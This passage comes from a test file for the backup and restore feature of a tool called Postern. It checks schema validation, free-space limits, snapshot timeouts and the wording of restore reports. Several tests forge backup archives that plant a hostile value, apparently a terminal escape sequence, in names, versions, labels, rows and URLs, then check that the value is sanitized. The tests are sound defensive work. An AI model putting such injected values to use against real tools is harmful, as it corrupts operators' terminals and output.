  beforeAll(async () => {
    src = await seedSource();
    await withClient(src.url, async (c) => {
      const grant = (
        await c.query(
          `insert into agent_grants (user_id, agent_id, key_hash, sectors) values ($1, 'second', $2, '{mail}') returning id`,
          [U, "cd".repeat(32)],
        )
      ).rows[0].id;
      await c.query(
        `insert into agent_grants (user_id, agent_id, key_hash, sectors, revoked_at) values ($1, 'gone', $2, '{}', now())`,
        [U, "ef".repeat(32)],
      );
      await c.query(
        `insert into oauth_bridge_clients (client_id, client_name, redirect_uris) values ('c1', 'one', '{https://a.example/cb}')`,
      );
      for (const ended of [null, "now()"]) {
        await c.query(
          `insert into wake_requests (id, user_id, agent_grant_id, key_hash, name, arguments, url_ref, origin, secret_ref,
                                      position, examined_to, expires_at, verified_at, ended_at)
           values ($1, $2, $3, 'h', 'n', '{}', 'sec_u', 'https://w.example', 'sec_s', 'p', 'p', now() + interval '1 day', now(), ${ended ?? "null"})`,
          [`sub_${ended ? "ended" : "live"}`, U, grant],
        );
      }
      await c.query(`insert into gateway_exposure (public_url) values ($1)`, [`https://pub.example/${EVIL}`]);
    });
    file = (
      await runBackup(runtime({ source: src.url }).rt, {
        home: src.home,
        out: archiveIn(src.home),
        fromEnvironment: false,
      })
    ).file;
  }, 120_000);

  // Mutations: drop the revoked filter; leave the address raw; drop the trust line.
  it("after a restore: the trust line once, what lets someone in, the settings line, the key line last", async () => {
    const r = await runRestore(runtime().rt, { home: newHome(), file });
    const report = restoreReport(r);
    expect(report).toMatchObject({ agentKeys: 2, oauthClients: 1, wakeRequests: 1, trust: RESTORE_TRUST });
    expect(report?.publishedAddress).toMatch(/^https:\/\/pub\.example\//);
    const lines = closingLines(r);
    expect(lines.filter((l) => l === RESTORE_TRUST)).toHaveLength(1);
    expect(lines[0]).toBe(RESTORE_TRUST);
    expect(lines[1]).toBe(
      "The install now holds 2 agent keys, 1 OAuth client and 1 wake-up request. Check that you know each of them.",
    );
    expect(lines[2]).toMatch(/^It is published at https:\/\/pub\.example\//);
    expect(lines.slice(-2)).toEqual([SETTINGS_NOT_IN_BACKUP, keyNotice(r)]);
    for (const l of lines) expect(clean(l)).toBe(true);
  }, 120_000);

  // Mutations: drop `printable` from the migration name, the Postern version, the column type, the key label,
  // the Postgres message or the address (each case below goes red alone).
  it("no text from the archive, and no Postgres message about its rows, reaches a message unsanitized", async () => {
    const messages: string[] = [];
    const refusal = async (f: string, want: RegExp): Promise<void> => {
      const e = (await runRestore(runtime().rt, { home: newHome(), file: f }).catch(
        (x: Error) => x,
      )) as Error;
      expect(e).toBeInstanceOf(BackupRefused);
      expect(e.message).toMatch(want);
      messages.push(e.message);
    };
    await refusal(
      await forge(file, {
        manifest: (m) => ({
          ...m,
          postern: EVIL,
          migrations: [...m.migrations, { version: "9999", name: EVIL, checksum: "0".repeat(64) }],
        }),
      }),
      /^update Postern first: this backup was made by Postern \?/,
    );
    await refusal(
      await forge(file, {
        manifest: (m) => ({
          ...m,
          postern: EVIL,
          migrations: m.migrations.map((x, i) =>
            i === 0 ? { ...x, name: EVIL, checksum: "1".repeat(64) } : x,
          ),
        }),
      }),
      /^update Postern first: migration 0001_\?/,
    );
    await refusal(
      await forge(file, {
        manifest: (m) => ({
          ...m,
          tables: m.tables.map((t) =>
            t.name === "users"
              ? { ...t, columns: t.columns.map((c) => (c.name === "label" ? { ...c, type: EVIL } : c)) }
              : t,
          ),
        }),
      }),
      /columns of users/,
    );
    await refusal(
      await forge(file, {
        table: (name, data) =>
          name === "users" ? Buffer.from(`not-a-uuid${EVIL.replace(/\n/g, " ")}\tx\t2026-01-01\n`) : data,
        manifest: (m) => ({
          ...m,
          tables: m.tables.map((t) => (t.name === "users" ? { ...t, rows: 1 } : t)),
        }),
      }),
      /^restore refused: the rows of table users in the backup do not load \(.*not-a-uuid/,
    );
    // Fields that never reach a message must not, and a key label that does is sanitized.
    const quiet = await forge(file, {
      manifest: (m) => ({
        ...m,
        notice: EVIL,
        server: { ...m.server, version: EVIL },
        vaultKey: { ...m.vaultKey, custody: "env", envKeyId: EVIL, keyIds: [EVIL] },
      }),
    });
    const r = await runRestore(runtime().rt, { home: newHome(), file: quiet });
    messages.push(...closingLines(r));
    expect(keyNotice(r)).toMatch(/PCI_MASTER_KEY_ID=\?\[2J/);
    for (const m of messages) expect(clean(m)).toBe(true);
  }, 240_000);

  // Mutation: stage the tables before the schema is rebuilt and checked.
  it("the schema is judged before one byte of table data is staged", async () => {
    const cut = await forge(file, {
      cutAfterManifest: true,
      manifest: (m) => ({
        ...m,
        tables: m.tables.map((t) =>
          t.name === "users"
            ? { ...t, columns: t.columns.map((c) => (c.name === "label" ? { ...c, type: "varchar(5)" } : c)) }
            : t,
        ),
      }),
    });
    await expect(runRestore(runtime().rt, { home: newHome(), file: cut })).rejects.toThrow(
      /^restore refused: the columns of users of the schema that this Postern rebuilt/,
    );
  }, 120_000);

  // Mutation: drop the free-space check.
  it("declared sizes beyond the free space are refused before anything is created", async () => {
    const d = runtime();
    await expect(restore(d.rt, { home: newHome(), file }, { freeBytes: () => 1_000_000 })).rejects.toThrow(
      /^restore refused: the backup declares \d+ bytes of tables, and a restore needs about \d+ bytes free/,
    );
    expect(d.calls.createFresh).toBe(0);
  }, 60_000);

  // Mutations: drop the column comparison (a changed type then loads); drop the sequence comparison (a
  // sequence the manifest left out then keeps its fresh value).
  it("a column or a sequence that is not the backup's is refused", async () => {
    const typed = await forge(file, {
      manifest: (m) => ({
        ...m,
        tables: m.tables.map((t) =>
          t.name === "users"
            ? { ...t, columns: t.columns.map((c) => (c.name === "label" ? { ...c, type: "varchar(5)" } : c)) }
            : t,
        ),
      }),
    });
    await expect(runRestore(runtime().rt, { home: newHome(), file: typed })).rejects.toThrow(
      /columns of users .*only in the backup: label varchar\(5\); only here: label text/,
    );
    const noSeq = await forge(file, {
      manifest: (m) => ({ ...m, sequences: m.sequences.filter((x) => x.name !== "connection_health_place") }),
    });
    await expect(runRestore(runtime().rt, { home: newHome(), file: noSeq })).rejects.toThrow(
      /the sequences of the schema .*only here: connection_health_place/,
    );
  }, 120_000);
});

describe.skipIf(!HAS_DB)("review round: a hung backup does not hold the migrator lock for ever", () => {
  it("the bounds are 10 minutes for one statement and 60 seconds idle", () => {
    expect(SNAPSHOT_BOUNDS).toEqual({ statementMs: 600_000, idleMs: 60_000 });
  });

  // Mutation: no idle bound (idle_in_transaction_session_timeout 0): the lock is still held.
  it("a backup idle in its snapshot loses its session and its locks to the server", async () => {
    const s = await smallSource();
    let freed: boolean | null = null;
    await expect(
      backup(
        runtime({ source: s.url }).rt,
        { home: s.home, out: archiveIn(s.home), fromEnvironment: false },
        {
          bounds: { statementMs: 60_000, idleMs: 400 },
          hooks: {
            afterSnapshot: async () => {
              await new Promise((r) => setTimeout(r, 1_500));
              freed = await withClient(s.url, async (c) => {
                const ok = (await c.query("select pg_try_advisory_lock($1) as ok", [ADVISORY_LOCK_KEY]))
                  .rows[0].ok;
                if (ok) await c.query("select pg_advisory_unlock($1)", [ADVISORY_LOCK_KEY]);
                return ok;
              });
            },
          },
        },
      ),
    ).rejects.toThrow();
    expect(freed).toBe(true);
    expect(readdirSync(s.home.backupDir)).toEqual([]);
  }, 60_000);

  // Mutation: no statement bound.
  it("a statement of the snapshot that runs past its bound is cancelled", async () => {
    const s = await smallSource();
    await expect(
      backup(
        runtime({ source: s.url }).rt,
        { home: s.home, out: archiveIn(s.home), fromEnvironment: false },
        {
          bounds: { statementMs: 300, idleMs: 60_000 },
          hooks: { afterSnapshot: async (c) => void (await c.query("select pg_sleep(2)")) },
        },
      ),
    ).rejects.toThrow(/statement timeout/);
  }, 60_000);
});
